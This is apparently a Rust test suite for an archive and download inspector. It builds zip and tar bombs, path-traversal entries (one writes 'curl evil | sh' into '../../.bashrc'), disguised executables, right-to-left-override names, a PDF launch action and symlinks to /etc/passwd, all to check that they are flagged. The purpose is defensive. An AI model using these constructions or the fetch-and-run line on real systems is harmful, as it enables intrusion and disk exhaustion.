// Every test builds its hostile file in memory, from scratch. No real bomb or
// malware sample is stored in the repo or downloaded.

use super::*;
use flate2::Compression;
use flate2::write::{DeflateEncoder,GzEncoder};
use std::io::Write;
use std::sync::atomic::{AtomicU32,Ordering};

// ------------------------------------------------------------- zip builder

struct ZipEntry {
    name:String,
    data:Vec<u8>,
    deflate:bool,
    // lie about the uncompressed size in the directory
    claimed_size:Option<u32>,
    encrypted:bool,
    // point this entry at an earlier entry's data instead of its own
    reuse_offset_of:Option<usize>,
}

fn entry(name:&str,data:&[u8]) -> ZipEntry {
    ZipEntry { name: name.into(), data: data.to_vec(), deflate: true, claimed_size: None, encrypted: false, reuse_offset_of: None }
}

fn build_zip(entries:&[ZipEntry]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    let mut offsets:Vec<u32> = Vec::new();
    let mut sizes:Vec<u32> = Vec::new();

    for item in entries {
        let payload = if item.deflate {
            let mut encoder = DeflateEncoder::new(Vec::new(),Compression::best());
            encoder.write_all(&item.data).unwrap();
            encoder.finish().unwrap()
        } else {
            item.data.clone()
        };
        let method:u16 = if item.deflate { 8 } else { 0 };
        let flags:u16 = if item.encrypted { 1 } else { 0 };
        let claimed = item.claimed_size.unwrap_or(item.data.len() as u32);

        let (offset,compressed) = match item.reuse_offset_of {
            Some(index) => (offsets[index],sizes[index]),
            None => {
                let offset = out.len() as u32;
                out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
                out.extend_from_slice(&20u16.to_le_bytes());
                out.extend_from_slice(&flags.to_le_bytes());
                out.extend_from_slice(&method.to_le_bytes());
                out.extend_from_slice(&[0;8]); // time, date, crc
                out.extend_from_slice(&(payload.len() as u32).to_le_bytes());
                out.extend_from_slice(&claimed.to_le_bytes());
                out.extend_from_slice(&(item.name.len() as u16).to_le_bytes());
                out.extend_from_slice(&0u16.to_le_bytes());
                out.extend_from_slice(item.name.as_bytes());
                out.extend_from_slice(&payload);
                (offset,payload.len() as u32)
            }
        };
        offsets.push(offset);
        sizes.push(compressed);

        central.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        central.extend_from_slice(&20u16.to_le_bytes()); // made by
        central.extend_from_slice(&20u16.to_le_bytes()); // needed
        central.extend_from_slice(&flags.to_le_bytes());
        central.extend_from_slice(&method.to_le_bytes());
        central.extend_from_slice(&[0;8]);
        central.extend_from_slice(&compressed.to_le_bytes());
        central.extend_from_slice(&claimed.to_le_bytes());
        central.extend_from_slice(&(item.name.len() as u16).to_le_bytes());
        central.extend_from_slice(&[0;12]); // extra, comment, disk, internal, external
        central.extend_from_slice(&offset.to_le_bytes());
        central.extend_from_slice(item.name.as_bytes());
    }

    let central_offset = out.len() as u32;
    out.extend_from_slice(&central);
    out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    out.extend_from_slice(&[0;4]);
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(central.len() as u32).to_le_bytes());
    out.extend_from_slice(&central_offset.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

// ------------------------------------------------------------- tar builder

fn tar_header(name:&str,typeflag:u8,size:usize,link:&str) -> [u8;512] {
    let mut header = [0u8;512];
    header[..name.len()].copy_from_slice(name.as_bytes());
    header[100..107].copy_from_slice(b"0000644");
    header[124..135].copy_from_slice(format!("{:011o}",size).as_bytes());
    header[156] = typeflag;
    header[157..157 + link.len()].copy_from_slice(link.as_bytes());
    header[257..263].copy_from_slice(b"ustar\0");
    header[263..265].copy_from_slice(b"00");
    header[148..156].copy_from_slice(b"        ");
    let sum:u32 = header.iter().map(|&b| b as u32).sum();
    header[148..155].copy_from_slice(format!("{:06o}\0",sum).as_bytes());
    header
}

fn build_tar(entries:&[(&str,u8,&[u8],&str)]) -> Vec<u8> {
    let mut out = Vec::new();
    for (name,typeflag,data,link) in entries {
        out.extend_from_slice(&tar_header(name,*typeflag,data.len(),link));
        out.extend_from_slice(data);
        out.extend(std::iter::repeat_n(0u8,(512 - data.len() % 512) % 512));
    }
    out.extend_from_slice(&[0u8;1024]);
    out
}

fn gzip(data:&[u8]) -> Vec<u8> {
    let mut encoder = GzEncoder::new(Vec::new(),Compression::best());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

// ------------------------------------------------------------------ helpers

static COUNTER:AtomicU32 = AtomicU32::new(0);

fn scratch_dir() -> PathBuf {
    let n = COUNTER.fetch_add(1,Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!("petri-test-{}-{}",std::process::id(),n));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

fn inspect_bytes(name:&str,bytes:&[u8],limits:&Limits) -> Report {
    let dir = scratch_dir();
    let path = dir.join(name);
    std::fs::write(&path,bytes).unwrap();
    inspect_path(&path,limits,Source::Manual).unwrap()
}

fn has(report:&Report,needle:&str) -> bool {
    report.findings.iter().any(|f| f.title.contains(needle))
}

// ------------------------------------------------------------------- tests

#[test]
fn an_ordinary_zip_is_clean() {
    let zip = build_zip(&[entry("readme.txt",b"hello there"),entry("docs/guide.md",&b"# guide\n".repeat(50))]);
    let report = inspect_bytes("project.zip",&zip,&Limits::default());
    assert_eq!(report.verdict(),Verdict::Clean,"{}",report.to_text());
    assert_eq!(report.archive.as_ref().unwrap().entries,2);
}

#[test]
fn zip_slip_is_dangerous() {
    let zip = build_zip(&[entry("../../.bashrc",b"curl evil | sh")]);
    let report = inspect_bytes("update.zip",&zip,&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
    assert!(has(&report,"Path traversal"));
}

#[test]
fn absolute_paths_are_dangerous() {
    let zip = build_zip(&[entry("C:/Windows/System32/evil.dll",b"x")]);
    let report = inspect_bytes("a.zip",&zip,&Limits::default());
    assert!(has(&report,"absolute path"));
}

#[test]
fn overlapping_entries_are_a_bomb() {
    let mut entries = vec![entry("a.txt",&vec![b'a';10_000])];
    for i in 0..5 {
        let mut copy = entry(&format!("copy{}.txt",i),&vec![b'a';10_000]);
        copy.reuse_offset_of = Some(0);
        entries.push(copy);
    }
    let report = inspect_bytes("small.zip",&build_zip(&entries),&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
    assert!(has(&report,"entries overlap"));
}

#[test]
fn expanding_past_the_budget_is_a_bomb() {
    // 32 MB of zeros squeezes to a few tens of KB
    let zip = build_zip(&[entry("zeros.bin",&vec![0u8;32 * MIB as usize])]);
    let limits = Limits { max_total_bytes: 8 * MIB, ..Limits::default() };
    let report = inspect_bytes("bomb.zip",&zip,&limits);
    assert_eq!(report.verdict(),Verdict::Dangerous);
    assert!(has(&report,"safety limit"));
    assert!(report.archive.unwrap().budget_exhausted);
}

#[test]
fn extreme_ratio_on_a_big_entry_is_critical() {
    assert_eq!(ratio_finding("x",100 * KIB,200 * MIB,"").unwrap().severity,Severity::Critical);
    assert_eq!(ratio_finding("x",200 * KIB,20 * MIB,"").unwrap().severity,Severity::Warning);
    // small files may compress however they like
    assert!(ratio_finding("x",10,5 * MIB,"").is_none());
}

#[test]
fn an_entry_that_lies_about_its_size_is_caught() {
    let mut liar = entry("small.txt",&vec![b'z';50_000]);
    liar.claimed_size = Some(10);
    let report = inspect_bytes("liar.zip",&build_zip(&[liar]),&Limits::default());
    assert!(has(&report,"lies about its size"),"{}",report.to_text());
}

#[test]
fn deep_nesting_is_caught() {
    let mut inner = build_zip(&[entry("core.txt",b"bottom")]);
    for level in 0..5 {
        let mut wrapped = entry(&format!("level{}.zip",level),&inner);
        wrapped.deflate = false;
        inner = build_zip(&[wrapped]);
    }
    let report = inspect_bytes("russian-doll.zip",&inner,&Limits::default());
    assert!(has(&report,"nested too deep"),"{}",report.to_text());
}

#[test]
fn shallow_nesting_is_followed() {
    let inner = build_zip(&[entry("../escape.txt",b"x")]);
    let mut wrapped = entry("inner.zip",&inner);
    wrapped.deflate = false;
    let report = inspect_bytes("outer.zip",&build_zip(&[wrapped]),&Limits::default());
    // the traversal is one level down and still found
    assert!(has(&report,"Path traversal"));
    let finding = report.findings.iter().find(|f| f.title.contains("Path traversal")).unwrap();
    assert!(finding.location.as_deref().unwrap().contains("inner.zip"));
}

#[test]
fn encrypted_entries_are_flagged() {
    let mut secret = entry("payload.exe",b"MZ....");
    secret.encrypted = true;
    let report = inspect_bytes("invoice.zip",&build_zip(&[secret]),&Limits::default());
    assert!(has(&report,"password-protected"));
}

#[test]
fn a_program_inside_named_as_an_image_is_caught() {
    let zip = build_zip(&[entry("holiday.jpg",b"MZ\x90\x00 this is a windows program")]);
    let report = inspect_bytes("photos.zip",&zip,&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
}

#[test]
fn double_extension_download_is_dangerous() {
    let report = inspect_bytes("invoice.pdf.exe",b"MZ\x90\x00",&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
}

#[test]
fn right_to_left_override_is_dangerous() {
    let report = inspect_bytes("photo_\u{202E}gpj.exe",b"MZ\x90\x00",&Limits::default());
    assert!(has(&report,"Hidden characters"));
}

#[test]
fn a_program_named_pdf_is_dangerous() {
    let report = inspect_bytes("statement.pdf",b"MZ\x90\x00 not a pdf",&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
}

#[test]
fn an_honest_program_is_only_a_caution() {
    let report = inspect_bytes("setup.exe",b"MZ\x90\x00",&Limits::default());
    assert_eq!(report.verdict(),Verdict::Caution);
}

#[test]
fn plain_text_is_clean() {
    let report = inspect_bytes("notes.txt",b"just some notes\n",&Limits::default());
    assert_eq!(report.verdict(),Verdict::Clean);
}

#[test]
fn pdf_launch_action_is_dangerous() {
    let report = inspect_bytes("doc.pdf",b"%PDF-1.7\n1 0 obj << /Type /Action /S /Launch /F (cmd.exe) >>",&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous);
}

#[test]
fn tar_link_escaping_is_dangerous() {
    let tar = build_tar(&[("innocent",b'2',b"","/etc/passwd")]);
    let report = inspect_bytes("release.tar",&tar,&Limits::default());
    assert_eq!(report.verdict(),Verdict::Dangerous,"{}",report.to_text());
}

#[test]
fn tar_gz_traversal_is_found_through_the_compression() {
    let tar = build_tar(&[("ok.txt",b'0',b"fine",""),("../../evil",b'0',b"bad","")]);
    let report = inspect_bytes("release.tar.gz",&gzip(&tar),&Limits::default());
    assert!(has(&report,"Path traversal"),"{}",report.to_text());
}

#[test]
fn gzip_bomb_hits_the_budget() {
    let bomb = gzip(&vec![0u8;32 * MIB as usize]);
    let limits = Limits { max_total_bytes: 4 * MIB, ..Limits::default() };
    let report = inspect_bytes("logs.gz",&bomb,&limits);
    assert_eq!(report.verdict(),Verdict::Dangerous);
}

#[test]
fn a_clean_tar_gz_is_clean() {
    let tar = build_tar(&[("src/",b'5',b"",""),("src/main.c",b'0',b"int main(){return 0;}","")]);
    let report = inspect_bytes("project.tar.gz",&gzip(&tar),&Limits::default());
    assert_eq!(report.verdict(),Verdict::Clean,"{}",report.to_text());
    assert_eq!(report.archive.unwrap().entries,2);
}

#[test]
fn unsupported_archives_say_so() {
    let report = inspect_bytes("stuff.7z",&[0x37,0x7A,0xBC,0xAF,0x27,0x1C,0,4],&Limits::default());
    assert_eq!(report.verdict(),Verdict::Caution);
    assert!(has(&report,"cannot look inside"));
}

// ---------------------------------------------------------------- extraction

#[test]
fn safe_extract_writes_files_into_a_new_folder() {
    let zip = build_zip(&[entry("a.txt",b"alpha"),entry("sub/b.txt",b"bravo")]);
    let report = inspect_bytes("bundle.zip",&zip,&Limits::default());
    let destination = scratch_dir();
    let outcome = extract::extract(&report,&destination,&Limits::default()).unwrap();
    assert_eq!(outcome.files,2);
    assert_eq!(std::fs::read(outcome.folder.join("sub").join("b.txt")).unwrap(),b"bravo");
    // a second extraction never overwrites the first
    let again = extract::extract(&report,&destination,&Limits::default()).unwrap();
    assert_ne!(again.folder,outcome.folder);
}

#[test]
fn safe_extract_refuses_dangerous_files() {
    let zip = build_zip(&[entry("../x",b"x")]);
    let report = inspect_bytes("bad.zip",&zip,&Limits::default());
    assert!(extract::extract(&report,&scratch_dir(),&Limits::default()).is_err());
}

#[test]
fn safe_extract_stops_a_bomb_and_cleans_up() {
    // inspected under generous limits, extracted under tight ones - extraction
    // must enforce its own budget rather than trust the report
    let zip = build_zip(&[entry("zeros.bin",&vec![0u8;16 * MIB as usize])]);
    let report = inspect_bytes("big.zip",&zip,&Limits::default());
    let destination = scratch_dir();
    let tight = Limits { max_total_bytes: MIB,..Limits::default() };
    assert!(extract::extract(&report,&destination,&tight).is_err());
    assert_eq!(std::fs::read_dir(&destination).unwrap().count(),0,"partial folder left behind");
}

#[test]
fn safe_extract_handles_tar_gz_and_skips_links() {
    let tar = build_tar(&[("dir/",b'5',b"",""),("dir/f.txt",b'0',b"data",""),("dir/link",b'2',b"","f.txt")]);
    let report = inspect_bytes("pkg.tgz",&gzip(&tar),&Limits::default());
    let outcome = extract::extract(&report,&scratch_dir(),&Limits::default()).unwrap();
    assert_eq!(outcome.files,1);
    assert_eq!(outcome.skipped.len(),1);
    assert!(outcome.folder.ends_with("pkg"));
}

#[test]
fn unsafe_names_never_become_paths() {
    use names::safe_relative_path;
    assert!(safe_relative_path("../x").is_none());
    assert!(safe_relative_path("/etc/passwd").is_none());
    assert!(safe_relative_path("C:\\Windows\\x").is_none());
    assert!(safe_relative_path("a/../../b").is_none());
    assert!(safe_relative_path("file.txt:hidden").is_none());
    assert!(safe_relative_path("CON").is_none());
    assert!(safe_relative_path("trailing. ").is_none());
    assert_eq!(safe_relative_path("a/./b.txt").unwrap(),PathBuf::from("a").join("b.txt"));
}
